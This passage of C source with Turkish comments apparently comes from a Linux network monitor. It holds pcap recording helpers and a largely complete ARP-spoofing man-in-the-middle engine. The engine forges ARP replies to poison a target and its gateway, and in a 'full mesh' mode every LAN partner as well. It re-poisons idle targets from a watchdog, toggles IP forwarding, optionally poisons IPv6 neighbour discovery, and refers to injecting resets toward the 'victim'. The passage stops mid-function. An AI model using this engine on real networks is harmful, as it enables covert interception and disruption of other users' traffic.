/* Ring nesli: full_monitor_clear sonrasi degisir; GUI tam yenileme karari verir */
unsigned full_monitor_generation(void) {
    return g_fm_gen;
}

int full_monitor_get_filtered(PacketRecord *out, int max_count, const char *filter_proto) {
    if (!out || max_count <= 0 || !filter_proto) return 0;
    platform_mutex_lock(&global_lock);
    if (!packet_buffer || packet_count <= 0) {
        platform_mutex_unlock(&global_lock);
        return 0;
    }
    int avail = packet_count;
    int newest = (write_idx - 1 + g_pkt_buf_cap) % g_pkt_buf_cap;
    int found = 0;
    for (int k = 0; k < avail && found < max_count; k++) {
        PacketRecord *p =
            &packet_buffer[(newest - k + g_pkt_buf_cap) % g_pkt_buf_cap];
        if (strcasecmp(p->protocol, filter_proto) == 0 ||
            strstr(p->protocol, filter_proto)) {
            out[found++] = *p;
        }
    }
    for (int a = 0, b = found - 1; a < b; a++, b--) {
        PacketRecord t = out[a]; out[a] = out[b]; out[b] = t;
    }
    platform_mutex_unlock(&global_lock);
    return found;
}

void full_monitor_get_stats(FullStats *s) {
    if (!s) return;
    /* The per-protocol counters are added to without the lock. */
    platform_mutex_lock(&global_lock);
#define COUNT(f) s->f = __atomic_load_n(&stats.f, __ATOMIC_RELAXED)
    COUNT(total); COUNT(tcp);  COUNT(udp);  COUNT(icmp); COUNT(arp);
    COUNT(dns);   COUNT(http); COUNT(tls);  COUNT(dhcp); COUNT(mdns);
    COUNT(pcap_recv); COUNT(pcap_drop); COUNT(pcap_ifdrop);
#undef COUNT
    platform_mutex_unlock(&global_lock);
}

/* ==================================================================
 *   PCAP DISK KAYDI — yakalanan kareler .pcap dosyasina yazilir
 * ================================================================== */

int full_monitor_pcap_record_start(const char *path) {
    if (!path || !path[0]) return -1;
    pthread_mutex_lock(&g_handle_lock);
    int have = pcap_handle != NULL;
    pthread_mutex_unlock(&g_handle_lock);
    if (!have) {
        fprintf(stderr, "[PCAP] Kayit baslatilamadi: aktif pcap handle yok\n");
        return -1;
    }
    if (!g_dump_lock_init) {
        platform_mutex_init(&g_dump_lock);
        g_dump_lock_init = 1;
    }
    platform_mutex_lock(&g_dump_lock);
    if (g_pcap_dumper) {
        platform_mutex_unlock(&g_dump_lock);
        return -2;  /* zaten kaydediyor */
    }
    pthread_mutex_lock(&g_handle_lock);
    g_pcap_dumper = pcap_handle ? pcap_dump_open(pcap_handle, path) : NULL;
    pthread_mutex_unlock(&g_handle_lock);
    if (!g_pcap_dumper) {
        platform_mutex_unlock(&g_dump_lock);
        fprintf(stderr, "[PCAP] Kayit dosyasi acilamadi: %s\n", path);
        return -3;
    }
    strncpy(g_pcap_dump_path, path, sizeof(g_pcap_dump_path) - 1);
    g_pcap_dump_bytes = 0;
    g_pcap_dump_packets = 0;
    platform_mutex_unlock(&g_dump_lock);
    fprintf(stderr, "[PCAP] Kayit basladi: %s\n", path);
    return 0;
}

void full_monitor_pcap_record_stop(void) {
    platform_mutex_lock(&g_dump_lock);
    if (g_pcap_dumper) {
        pcap_dump_flush(g_pcap_dumper);
        pcap_dump_close(g_pcap_dumper);
        g_pcap_dumper = NULL;
    }
    platform_mutex_unlock(&g_dump_lock);
    fprintf(stderr, "[PCAP] Recording stopped (%llu packets)\n", g_pcap_dump_packets);
}

int full_monitor_pcap_record_is_active(void) {
    return g_pcap_dumper ? 1 : 0;
}

void full_monitor_pcap_record_path(char *out, int max_len) {
    if (!out || max_len <= 0) return;
    platform_mutex_lock(&g_dump_lock);
    if (g_pcap_dump_path[0])
        strncpy(out, g_pcap_dump_path, (size_t)(max_len - 1));
    else
        out[0] = '\0';
    platform_mutex_unlock(&g_dump_lock);
}

unsigned long long full_monitor_pcap_record_bytes(void) {
    platform_mutex_lock(&g_dump_lock);
    unsigned long long b = g_pcap_dump_bytes;
    platform_mutex_unlock(&g_dump_lock);
    if (!g_pcap_dumper || g_pcap_dump_path[0] == '\0') return b;
    /* Gercek disk boyutunu sor (pcap_dump yazimi tamponludur) */
    struct stat st;
    if (stat(g_pcap_dump_path, &st) == 0) return (unsigned long long)st.st_size;
    return b;
}

/* handle_packet'ten cagrilir: kayit aktifse 1 kare yaz */
static void pcap_dump_record(const struct pcap_pkthdr *header, const u_char *packet) {
    if (!g_pcap_dumper) return;
    platform_mutex_lock(&g_dump_lock);
    if (!g_pcap_dumper) {   /* lock beklerken kapatilmis olabilir */
        platform_mutex_unlock(&g_dump_lock);
        return;
    }
    pcap_dump((u_char *)g_pcap_dumper, header, packet);
    g_pcap_dump_packets++;
    g_pcap_dump_bytes += (unsigned long long)header->caplen;
    platform_mutex_unlock(&g_dump_lock);
}

/* ==================================================================
 *   ARP SPOOF ENGINE — Ağdaki diğer cihazların trafiğini yakalamak için
 *   MITM (Man-in-the-Middle) ARP zehirleme motoru.
 *
 *   Çalışma prensibi:
 *   1. Hedef cihaza "gateway'in MAC'i benim MAC'im" der
 *   2. Gateway'e "hedef cihazın MAC'i benim MAC'im" der
 *   3. IP forwarding açılır, trafik bizden geçer
 *   4. pcap zaten promiscuous modda çalıştığı için bu trafiği yakalar
 * ================================================================== */


/* ARP spoof state */
static atomic_int g_arp_spoof_running = 0;
static platform_thread_t g_arp_thread;
static unsigned char g_gateway_mac[6];
static unsigned char g_target_mac[6];
static int     g_target_mac_valid = 0;
static unsigned char g_my_mac[6];
static char g_spoof_target_ip[MAX_IP_LEN] = {0};
static char g_spoof_gateway_ip[MAX_IP_LEN] = {0};
static char g_spoof_iface[MAX_IFACE_LEN] = {0};
static atomic_int g_arp_raw_fd = -1;
static int g_ip_forward_original = -1;
static int g_ipv6_forward_original = -1;
static int g_ip_forward_saved = 0;
static int g_ipv6_forward_saved = 0;

/* ---- Sprint 1: DAI / Client Isolation + restorasyon jurnali ---- */
static atomic_int g_spoof_thread_alive = 0;
static atomic_int g_dai_warning = 0;
static atomic_int g_spoof_forward_seen = 0;
static atomic_int g_spoof_eval_done = 0;
static atomic_int g_in_signal_restore = 0;
static atomic_int g_spoof_guards_installed = 0;
static atomic_int g_spoof_atexit_installed = 0;
static int64_t g_spoof_start_ms = 0;

/* ---- ARP spoof watchdog: trafik gorulmeyen hedefleri yeniden zehirle ---- */
static double g_target_last_seen = 0.0;
static atomic_int g_gateway_mac_valid = 0;

/* ---- NDP (IPv6) zehirleme ---- */
#ifndef ETH_P_IPV6
#define ETH_P_IPV6 0x86DD
#endif
static int     g_ndp_running = 0;
static char    g_gateway_v6[INET6_ADDRSTRLEN] = {0};
static int     g_gateway_v6_valid = 0;
static unsigned char g_gateway_v6_mac[6];
static int     g_gateway_v6_mac_valid = 0;
static atomic_int g_ndp_raw_fd = -1;

/* ---- Coklu hedef spoof (tum ag MITM) ---- */
#define MAX_SPOOF_TARGETS ARP_SPOOF_MAX_TARGETS
typedef struct {
    char ip[MAX_IP_LEN];
    unsigned char mac[6];
    int  mac_valid;
    double last_seen;   /* bu hedefin son paket gorulme zamani (watchdog) */
} SpoofTarget;

static SpoofTarget g_spoof_targets[MAX_SPOOF_TARGETS];
static int  g_spoof_target_count = 0;
static platform_mutex_t g_spoof_lock;
static int  g_spoof_lock_init = 0;

/* ---- TAM MITM (full mesh): tek hedef izlerken hedefin LAN'daki tum
 *      partner cihazlarla olan trafigini de ele gecir.
 *      Hedefe: "partner'in IP'si = benim MAC" + partnere: "hedefin
 *      IP'si = benim MAC" seklinde 2xN ARP reply gonderilir. ---- */
#define MAX_SPOOF_PARTNERS 256
static SpoofTarget g_spoof_partners[MAX_SPOOF_PARTNERS];
static int  g_spoof_partner_count = 0;
static int  g_full_mitm_mode = 0;

/* ---- Sprint 1: on-hazirlanmis ARP restorasyon jurnali ----
 * Sinyal geldiginde (SIGTERM vb.) async-signal-safe sekilde sendto ile
 * 5 burst gercek MAC eslemesi gonderilir; hedef/gateway ARP tablolari
 * 2 saniyeden kisa surede orijinal haline doner. */
#define SPOOF_RESTORE_BURSTS 5
#define SPOOF_RESTORE_MAX_FRAMES ((MAX_SPOOF_TARGETS + MAX_SPOOF_PARTNERS + 4) * 2)
typedef struct {
    unsigned char frame[42];
    unsigned char dst_mac[6];
} SpoofRestoreFrame;
static SpoofRestoreFrame g_restore_journal[2][SPOOF_RESTORE_MAX_FRAMES];
static atomic_int g_restore_active = -1;
static atomic_int g_restore_count[2] = {0, 0};
static atomic_int g_restore_fd = -1;
static atomic_int g_restore_ifindex = 0;
static atomic_int g_restore_sent_total = 0;

struct SpoofGuardSig {
    int signo;
    struct sigaction old;
};
static struct SpoofGuardSig g_spoof_guard_sigs[5];
static int g_spoof_guard_sig_n = 0;

/* --- Yardımcı: Kendi MAC adresimizi al --- */
static int spoof_get_own_mac(const char *iface, unsigned char *mac) {
    struct ifreq ifr;
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return -1;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);
    if (ioctl(fd, SIOCGIFHWADDR, &ifr) < 0) { close(fd); return -1; }
    memcpy(mac, ifr.ifr_hwaddr.sa_data, 6);
    close(fd);
    return 0;
}

/* --- Yardımcı: Kendi IP adresimizi al --- */
static int spoof_get_own_ip(const char *iface, char *ip_out, int ip_len) {
    struct ifreq ifr;
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) return -1;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);
    ifr.ifr_addr.sa_family = AF_INET;
    if (ioctl(fd, SIOCGIFADDR, &ifr) < 0) { close(fd); return -1; }
    struct sockaddr_in *sa = (struct sockaddr_in *)&ifr.ifr_addr;
    strncpy(ip_out, inet_ntoa(sa->sin_addr), ip_len - 1);
    close(fd);
    return 0;
}

/* --- ARP resolve: Bir IP'nin MAC adresini bul --- */
static int arp_resolve_mac(const char *ip, unsigned char *mac_out, const char *iface) {
    int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
    if (fd < 0) {
        fprintf(stderr, "[ARP_SPOOF] Raw socket acilamadi (root/cap_net_raw gerekli)\n");
        return -1;
    }

    unsigned int ifindex = if_nametoindex(iface);
    if (ifindex == 0) { close(fd); return -1; }

    struct sockaddr_ll addr;
    memset(&addr, 0, sizeof(addr));
    addr.sll_family   = AF_PACKET;
    addr.sll_ifindex  = ifindex;
    addr.sll_protocol = htons(ETH_P_ARP);

    /* Kendi MAC ve IP */
    unsigned char own_mac[6];
    char own_ip[16] = {0};
    if (spoof_get_own_mac(iface, own_mac) < 0) { close(fd); return -1; }
    if (spoof_get_own_ip(iface, own_ip, sizeof(own_ip)) < 0) { close(fd); return -1; }

    /* ARP Request paketi oluştur (Ethernet header + ARP header = 42 bytes) */
    unsigned char buf[64];
    memset(buf, 0, sizeof(buf));

    /* Ethernet header */
    memset(buf, 0xff, 6);                   /* dst: broadcast */
    memcpy(buf + 6, own_mac, 6);            /* src: bizim MAC */
    buf[12] = 0x08; buf[13] = 0x06;         /* EtherType: ARP */

    /* ARP header */
    buf[14] = 0x00; buf[15] = 0x01;         /* Hardware type: Ethernet */
    buf[16] = 0x08; buf[17] = 0x00;         /* Protocol type: IPv4 */
    buf[18] = 0x06;                          /* Hardware address length */
    buf[19] = 0x04;                          /* Protocol address length */
    buf[20] = 0x00; buf[21] = 0x01;         /* Opcode: ARP Request */

    memcpy(buf + 22, own_mac, 6);            /* Sender MAC */
    struct in_addr src_in;
    inet_pton(AF_INET, own_ip, &src_in);
    memcpy(buf + 28, &src_in, 4);            /* Sender IP */

    memset(buf + 32, 0x00, 6);               /* Target MAC: unknown */
    struct in_addr dst_in;
    inet_pton(AF_INET, ip, &dst_in);
    memcpy(buf + 38, &dst_in, 4);            /* Target IP */

    /* Gönder */
    if (sendto(fd, buf, 42, 0, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(fd);
        return -1;
    }

    /* Yanıt bekle (timeout 3 sn) */
    struct timeval tv = {1, 0};
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    unsigned char resp[128];
    int result = -1;
    for (int attempt = 0; attempt < 100; attempt++) {
        int n = recvfrom(fd, resp, sizeof(resp), 0, NULL, NULL);
        if (n <= 0) break;
        if (n < 42) continue;

        /* ARP Reply mi? */
        int arp_opcode = (resp[20] << 8) | resp[21];
        if (arp_opcode != 2) continue;

        /* Doğru IP'den mi geliyor? */
        char resp_ip[16];
        snprintf(resp_ip, sizeof(resp_ip), "%d.%d.%d.%d",
                 resp[28], resp[29], resp[30], resp[31]);
        if (strcmp(resp_ip, ip) == 0) {
            memcpy(mac_out, resp + 22, 6);  /* Sender MAC */
            result = 0;
            break;
        }
    }
    close(fd);
    return result;
}

/* --- Sahte ARP Reply gönder --- */
static void send_arp_reply(int raw_fd, const char *iface,
                           const unsigned char *src_mac, const char *src_ip,
                           const unsigned char *dst_mac, const char *dst_ip) {
    unsigned char buf[42];
    memset(buf, 0, sizeof(buf));

    /* Ethernet header */
    memcpy(buf, dst_mac, 6);                 /* dst MAC */
    memcpy(buf + 6, src_mac, 6);             /* src MAC (bizim MAC) */
    buf[12] = 0x08; buf[13] = 0x06;         /* EtherType: ARP */

    /* ARP Reply */
    buf[14] = 0x00; buf[15] = 0x01;         /* Hardware: Ethernet */
    buf[16] = 0x08; buf[17] = 0x00;         /* Protocol: IPv4 */
    buf[18] = 0x06; buf[19] = 0x04;         /* Lengths */
    buf[20] = 0x00; buf[21] = 0x02;         /* Opcode: Reply */

    memcpy(buf + 22, src_mac, 6);            /* Sender MAC (bizim MAC) */
    struct in_addr sin;
    inet_pton(AF_INET, src_ip, &sin);
    memcpy(buf + 28, &sin, 4);               /* Sender IP (sahte — gateway veya hedef IP) */

    memcpy(buf + 32, dst_mac, 6);            /* Target MAC */
    inet_pton(AF_INET, dst_ip, &sin);
    memcpy(buf + 38, &sin, 4);               /* Target IP */

    struct sockaddr_ll addr;
    memset(&addr, 0, sizeof(addr));
    addr.sll_family   = AF_PACKET;
    addr.sll_ifindex  = if_nametoindex(iface);
    addr.sll_protocol = htons(ETH_P_ARP);
    memcpy(addr.sll_addr, dst_mac, 6);
    addr.sll_halen    = 6;

    sendto(raw_fd, buf, 42, 0, (struct sockaddr *)&addr, sizeof(addr));
}

/* ---- Sprint 1: ARP restore jurnali + sinyal/atexit korumasi ---- */
static int64_t spoof_now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (int64_t)ts.tv_sec * 1000LL + ts.tv_nsec / 1000000LL;
}

static void spoof_build_arp_reply(unsigned char frame[42],
                                  const unsigned char src_mac[6], const char *src_ip,
                                  const unsigned char dst_mac[6], const char *dst_ip) {
    memset(frame, 0, 42);
    memcpy(frame, dst_mac, 6);
    memcpy(frame + 6, src_mac, 6);
    frame[12] = 0x08; frame[13] = 0x06;       /* EtherType ARP */
    frame[14] = 0x00; frame[15] = 0x01;       /* Ethernet */
    frame[16] = 0x08; frame[17] = 0x00;       /* IPv4 */
    frame[18] = 0x06; frame[19] = 0x04;       /* hlen/plen */
    frame[20] = 0x00; frame[21] = 0x02;       /* ARP Reply */
    memcpy(frame + 22, src_mac, 6);
    struct in_addr sin;
    if (inet_pton(AF_INET, src_ip, &sin) == 1) memcpy(frame + 28, &sin, 4);
    memcpy(frame + 32, dst_mac, 6);
    if (inet_pton(AF_INET, dst_ip, &sin) == 1) memcpy(frame + 38, &sin, 4);
}

static void spoof_journal_add(int slot, int *count,
                              const unsigned char src_mac[6], const char *src_ip,
                              const unsigned char dst_mac[6], const char *dst_ip) {
    if (*count >= SPOOF_RESTORE_MAX_FRAMES) return;
    SpoofRestoreFrame *f = &g_restore_journal[slot][*count];
    spoof_build_arp_reply(f->frame, src_mac, src_ip, dst_mac, dst_ip);
    memcpy(f->dst_mac, dst_mac, 6);
    (*count)++;
}

/* Cagiran g_spoof_lock'u tutar. Cift tampon: sinyal keserse eski gecerli
 * jurnal okunmaya devam eder, yeni jurnal bitince aktif isaretci atlanir. */
static void spoof_journal_rebuild_locked(void) {
    if (!g_spoof_lock_init) return;
    int next = (g_restore_active == 0) ? 1 : 0;
    int count = 0;
    if (g_gateway_mac_valid && g_spoof_gateway_ip[0]) {
        if (g_spoof_target_ip[0]) {
            if (g_target_mac_valid) {
                /* Hedefe: gateway IP = gercek gateway MAC */
                spoof_journal_add(next, &count, g_gateway_mac, g_spoof_gateway_ip,
                                  g_target_mac, g_spoof_target_ip);
                /* Gateway'e: hedef IP = gercek hedef MAC */
                spoof_journal_add(next, &count, g_target_mac, g_spoof_target_ip,
                                  g_gateway_mac, g_spoof_gateway_ip);
            }
            if (g_full_mitm_mode && g_target_mac_valid) {
                for (int i = 0; i < g_spoof_partner_count; i++) {
                    SpoofTarget *pt = &g_spoof_partners[i];
                    if (!pt->mac_valid || !pt->ip[0]) continue;
                    spoof_journal_add(next, &count, pt->mac, pt->ip,
                                      g_target_mac, g_spoof_target_ip);
                    spoof_journal_add(next, &count, g_target_mac, g_spoof_target_ip,
                                      pt->mac, pt->ip);
                }
            }
        } else {
            for (int i = 0; i < g_spoof_target_count; i++) {
                SpoofTarget *t = &g_spoof_targets[i];
                if (!t->mac_valid || !t->ip[0]) continue;
                spoof_journal_add(next, &count, g_gateway_mac, g_spoof_gateway_ip,
                                  t->mac, t->ip);
                spoof_journal_add(next, &count, t->mac, t->ip,
                                  g_gateway_mac, g_spoof_gateway_ip);
            }
        }
    }
    g_restore_count[next] = count;
    g_restore_fd = g_arp_raw_fd;
    g_restore_ifindex = g_spoof_iface[0] ? (sig_atomic_t)if_nametoindex(g_spoof_iface) : 0;
    __sync_synchronize();
    g_restore_active = (count > 0) ? (sig_atomic_t)next : -1;
}

/* Async-signal-safe restorasyon: jurnaldeki gercek MAC eslemelerini 5 burst
 * halinde gonderir, ip_forward degerlerini orijinaline dondurur. */
static void spoof_signal_restore(void) {
    int idx = (int)g_restore_active;
    if (idx >= 0 && idx <= 1) {
        int fd = (int)g_restore_fd;
        int ifindex = (int)g_restore_ifindex;
        int count = (int)g_restore_count[idx];
        if (fd >= 0 && ifindex > 0 && count > 0) {
            struct sockaddr_ll addr;
            memset(&addr, 0, sizeof(addr));
            addr.sll_family = AF_PACKET;
            addr.sll_protocol = htons(ETH_P_ARP);
            addr.sll_ifindex = ifindex;
            addr.sll_halen = 6;
            struct timespec ts = {0, 5000000L};  /* 5 ms */
            for (int rep = 0; rep < SPOOF_RESTORE_BURSTS; rep++) {
                for (int i = 0; i < count; i++) {
                    SpoofRestoreFrame *f = &g_restore_journal[idx][i];
                    memcpy(addr.sll_addr, f->dst_mac, 6);
                    sendto(fd, f->frame, 42, 0, (struct sockaddr *)&addr, sizeof(addr));
                }
                if (rep < SPOOF_RESTORE_BURSTS - 1) nanosleep(&ts, NULL);
            }
            g_restore_sent_total += count * SPOOF_RESTORE_BURSTS;
        }
        g_restore_active = -1;
    }
    if (g_ip_forward_saved) {
        int fd = open("/proc/sys/net/ipv4/ip_forward", O_WRONLY);
        if (fd >= 0) {
            char c = (g_ip_forward_original > 0) ? '1' : '0';
            ssize_t wr = write(fd, &c, 1); (void)wr;
            close(fd);
        }
    }
    if (g_ipv6_forward_saved) {
        int fd = open("/proc/sys/net/ipv6/conf/all/forwarding", O_WRONLY);
        if (fd >= 0) {
            char c = (g_ipv6_forward_original > 0) ? '1' : '0';
            ssize_t wr = write(fd, &c, 1); (void)wr;
            close(fd);
        }
    }
}

static void spoof_signal_handler(int sig) {
    if (g_in_signal_restore) {
        if (sig == SIGSEGV || sig == SIGABRT || sig == SIGBUS || sig == SIGILL)
            _exit(128 + sig);
        return;
    }
    g_in_signal_restore = 1;
    if (g_arp_spoof_running) spoof_signal_restore();
    g_in_signal_restore = 0;

    struct sigaction *old = NULL;
    for (int i = 0; i < g_spoof_guard_sig_n; i++) {
        if (g_spoof_guard_sigs[i].signo == sig) { old = &g_spoof_guard_sigs[i].old; break; }
    }
    if (old && old->sa_handler != SIG_DFL && old->sa_handler != SIG_IGN) {
        if (old->sa_flags & SA_SIGINFO) old->sa_sigaction(sig, NULL, NULL);
        else old->sa_handler(sig);
        return;
    }
    signal(sig, SIG_DFL);
    raise(sig);
}

static void spoof_atexit_handler(void) {
    if (g_arp_spoof_running) {
        g_in_signal_restore = 1;
        spoof_signal_restore();
        g_in_signal_restore = 0;
    }
}

static void spoof_guards_install(void) {
    if (!g_spoof_atexit_installed) {
        atexit(spoof_atexit_handler);
        g_spoof_atexit_installed = 1;
    }
    if (g_spoof_guards_installed) return;
    int sigs[5] = { SIGINT, SIGTERM, SIGSEGV, SIGABRT, SIGHUP };
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = spoof_signal_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    g_spoof_guard_sig_n = 0;
    for (int i = 0; i < 5; i++) {
        struct sigaction old;
        if (sigaction(sigs[i], &sa, &old) == 0) {
            g_spoof_guard_sigs[g_spoof_guard_sig_n].signo = sigs[i];
            g_spoof_guard_sigs[g_spoof_guard_sig_n].old = old;
            g_spoof_guard_sig_n++;
        }
    }
    g_spoof_guards_installed = 1;
}

/* MAC string ("aa:bb:cc:dd:ee:ff") -> 6 byte */
static int spoof_parse_mac(const char *s, unsigned char mac[6]) {
    unsigned int b[6];
    if (!s || sscanf(s, "%x:%x:%x:%x:%x:%x",
                     &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) != 6)
        return -1;
    for (int i = 0; i < 6; i++) mac[i] = (unsigned char)b[i];
    return 0;
}

/* --- ARP Spoof watchdog / yardimci fonksiyonlar --- */
static int spoof_is_target_ip(const char *ip) {
    if (!ip || !ip[0]) return 0;
    if (g_spoof_target_ip[0] && strcmp(ip, g_spoof_target_ip) == 0) return 1;
    for (int i = 0; i < g_spoof_target_count; i++) {
        if (strcmp(ip, g_spoof_targets[i].ip) == 0) return 1;
    }
    return 0;
}

/* Partner listesinde mi (tam MITM partneri) */
static int spoof_is_partner_ip(const char *ip) {
    if (!ip || !ip[0]) return 0;
    for (int i = 0; i < g_spoof_partner_count; i++) {
        if (strcmp(ip, g_spoof_partners[i].ip) == 0) return 1;
    }
    return 0;
}

/* Bir hedef IP icin kayitli son gorulme zamani (epoch saniye) */
static double spoof_target_last_seen_raw(const char *ip) {
    if (!ip || !ip[0]) return 0.0;
    if (g_spoof_target_ip[0] && strcmp(ip, g_spoof_target_ip) == 0)
        return g_target_last_seen;
    for (int i = 0; i < g_spoof_target_count; i++) {
        if (strcmp(ip, g_spoof_targets[i].ip) == 0)
            return g_spoof_targets[i].last_seen;
    }
    return 0.0;
}

/* Tek hedefi yeniden zehirle (watchdog) */
static void spoof_repoison_target(int raw_fd, SpoofTarget *t) {
    if (!t || !t->mac_valid || raw_fd < 0) return;
    send_arp_reply(raw_fd, g_spoof_iface, g_my_mac, g_spoof_gateway_ip, t->mac, t->ip);
    send_arp_reply(raw_fd, g_spoof_iface, g_my_mac, t->ip, g_gateway_mac, g_spoof_gateway_ip);
}

/* Watchdog: son 5 saniyede trafigi gorulmeyen hedefi yeniden zehirle */
static void arp_spoof_watchdog(int raw_fd, int single_mode) {
    double now = (double)time(NULL);
    if (raw_fd < 0) return;
    int acted = 0;

    platform_mutex_lock(&g_spoof_lock);
    if (single_mode) {
        if (g_target_mac_valid &&
            g_target_last_seen > 0 &&
            (now - g_target_last_seen) > 5.0) {
            send_arp_reply(raw_fd, g_spoof_iface,
                           g_my_mac, g_spoof_gateway_ip,
                           g_target_mac, g_spoof_target_ip);
            send_arp_reply(raw_fd, g_spoof_iface,
                           g_my_mac, g_spoof_target_ip,
                           g_gateway_mac, g_spoof_gateway_ip);
            /* TAM MITM: partner kanallarini da yeniden zehirle */
            if (g_full_mitm_mode) {
                for (int i = 0; i < g_spoof_partner_count; i++) {
                    SpoofTarget *pt = &g_spoof_partners[i];
                    if (!pt->mac_valid || !pt->ip[0]) continue;
                    send_arp_reply(raw_fd, g_spoof_iface,
                                   g_my_mac, pt->ip,
                                   g_target_mac, g_spoof_target_ip);
                    send_arp_reply(raw_fd, g_spoof_iface,
                                   g_my_mac, g_spoof_target_ip,
                                   pt->mac, pt->ip);
                }
            }
            g_target_last_seen = now;
            acted = 1;
        }
    } else {
        for (int i = 0; i < g_spoof_target_count; i++) {
            SpoofTarget *t = &g_spoof_targets[i];
            if (t->last_seen <= 0 || (now - t->last_seen) <= 5.0) continue;
            spoof_repoison_target(raw_fd, t);
            t->last_seen = now;
            acted = 1;
        }
    }
    platform_mutex_unlock(&g_spoof_lock);

    (void)acted;
}

static int spoof_ip_is_unicast_v4(const char *ip) {
    unsigned int a = 0, b = 0, c = 0, d = 0;
    if (!ip || sscanf(ip, "%u.%u.%u.%u", &a, &b, &c, &d) != 4) return 0;
    if (a == 0 || a >= 224 || a == 127) return 0;
    return 1;
}

/* handle_packet'ten cagrilir: hedef trafigini not et (running degilse aninda don) */
static void arp_spoof_note_seen(PacketRecord *pkt) {
    if (!g_arp_spoof_running) return;   /* spoof kapaliysa hicbir kilide dokunma */
    if (!pkt || !pkt->src_ip[0]) return;
    double now = pkt->timestamp > 0 ? pkt->timestamp : (double)time(NULL);
    platform_mutex_lock(&g_spoof_lock);
    /* DAI / Client Isolation sezgisi: zehirleme sonrasi hedefe giden/donen
     * tekil (unicast) trafik goruluyorsa yonlendirme calisiyor demektir. */
    if ((g_spoof_target_ip[0] || g_spoof_target_count > 0) &&
        (spoof_is_target_ip(pkt->src_ip) || spoof_is_target_ip(pkt->dst_ip)) &&
        spoof_ip_is_unicast_v4(pkt->src_ip) && spoof_ip_is_unicast_v4(pkt->dst_ip)) {
        g_spoof_forward_seen = 1;
    }
    if (spoof_is_target_ip(pkt->src_ip)) {
        if (g_spoof_target_ip[0]) {
            g_target_last_seen = now;
        } else {
            for (int i = 0; i < g_spoof_target_count; i++) {
                if (strcmp(pkt->src_ip, g_spoof_targets[i].ip) == 0) {
                    g_spoof_targets[i].last_seen = now;
                    break;
                }
            }
        }
    } else if (g_full_mitm_mode && g_spoof_target_ip[0] &&
               spoof_is_partner_ip(pkt->src_ip)) {
        /* TAM MITM: hedef <-> partner trafigi bizden gecti => hedef aktif */
        g_target_last_seen = now;
    }
    platform_mutex_unlock(&g_spoof_lock);
}

/* Public: hedef IP icin son trafik zamani (saniye cinsinden, -1 = hic gorulmedi) */
double arp_spoof_target_last_seen(const char *ip) {
    double now = (double)time(NULL);
    double seen = spoof_target_last_seen_raw(ip);
    if (seen <= 0) return -1.0;
    return now - seen;
}

/* --- ARP Spoof döngüsü (ayrı thread) --- */
static void *arp_spoof_loop(void *arg) {
    (void)arg;
    g_spoof_thread_alive = 1;

    /* TX-only AF_PACKET socket: protocol 0 avoids queueing RX packets in kernel buffer */
    int raw_fd = socket(AF_PACKET, SOCK_RAW, 0);
    if (raw_fd < 0) {
        fprintf(stderr, "[ARP_SPOOF] Raw socket acilamadi\n");
        g_arp_spoof_running = 0;
        g_spoof_thread_alive = 0;
        return NULL;
    }
    g_arp_raw_fd = raw_fd;
    g_restore_fd = raw_fd;
    g_restore_ifindex = g_spoof_iface[0] ? (sig_atomic_t)if_nametoindex(g_spoof_iface) : 0;

    /* Gateway MAC'ini çöz */
    fprintf(stderr, "[ARP_SPOOF] Gateway MAC cozuluyor: %s\n", g_spoof_gateway_ip);
    unsigned char gw_found[6];
    if (arp_resolve_mac(g_spoof_gateway_ip, gw_found, g_spoof_iface) < 0) {
        fprintf(stderr, "[ARP_SPOOF] Gateway MAC bulunamadi: %s\n", g_spoof_gateway_ip);
        close(raw_fd);
        g_arp_raw_fd = -1;
        g_restore_fd = -1;
        g_restore_ifindex = 0;
        g_arp_spoof_running = 0;
        g_spoof_thread_alive = 0;
        return NULL;
    }
    platform_mutex_lock(&g_spoof_lock);   /* the engine thread may be syncing targets */
    memcpy(g_gateway_mac, gw_found, 6);
    g_gateway_mac_valid = 1;
    platform_mutex_unlock(&g_spoof_lock);
    fprintf(stderr, "[ARP_SPOOF] Gateway MAC: %02x:%02x:%02x:%02x:%02x:%02x\n",
            g_gateway_mac[0], g_gateway_mac[1], g_gateway_mac[2],
            g_gateway_mac[3], g_gateway_mac[4], g_gateway_mac[5]);
    /* Arbiter: kurban->sunucu yonu RST icin gateway MAC'i kaydet */
    arbiter_set_gateway_mac(g_gateway_mac);

    /* IPv6 (NDP) zehirleme varsayilan olarak kapali: SLAAC accept_ra ve
     * gizlilik IPv6 adresleriyle modern cihazlarin internetini kesebilir.
     * Isteyen ASHWIRE_ENABLE_NDP_SPOOF=1 ile acabilir. */
    const char *ndp_env = getenv("ASHWIRE_ENABLE_NDP_SPOOF");
    if (ndp_env && strcmp(ndp_env, "1") == 0) {
        if (ndp_resolve_gateway_v6(g_gateway_v6, sizeof(g_gateway_v6)) == 0) {
            g_gateway_v6_valid = 1;
            memcpy(g_gateway_v6_mac, g_gateway_mac, 6);
            g_gateway_v6_mac_valid = 1;
            int ndp_fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_IPV6));
            if (ndp_fd >= 0) {
                g_ndp_raw_fd = ndp_fd;
                g_ndp_running = 1;
                fprintf(stderr, "[NDP] IPv6 zehirleme soketi acildi, GW6: %s\n", g_gateway_v6);
            } else {
                fprintf(stderr, "[NDP] IPv6 raw soket acilamadi (root gerekli)\n");
            }
        } else {
            fprintf(stderr, "[NDP] Gateway IPv6 cozulemedi, IPv6 zehirleme devre disi\n");
        }
    }

    /* Tek hedefli moddaysa hedef MAC'i onceden coz */
    int single_mode = (g_spoof_target_ip[0] != '\0');
    g_target_mac_valid = 0;
    if (single_mode) {
        fprintf(stderr, "[ARP_SPOOF] Hedef MAC cozuluyor: %s\n", g_spoof_target_ip);
        if (arp_resolve_mac(g_spoof_target_ip, g_target_mac, g_spoof_iface) == 0) {
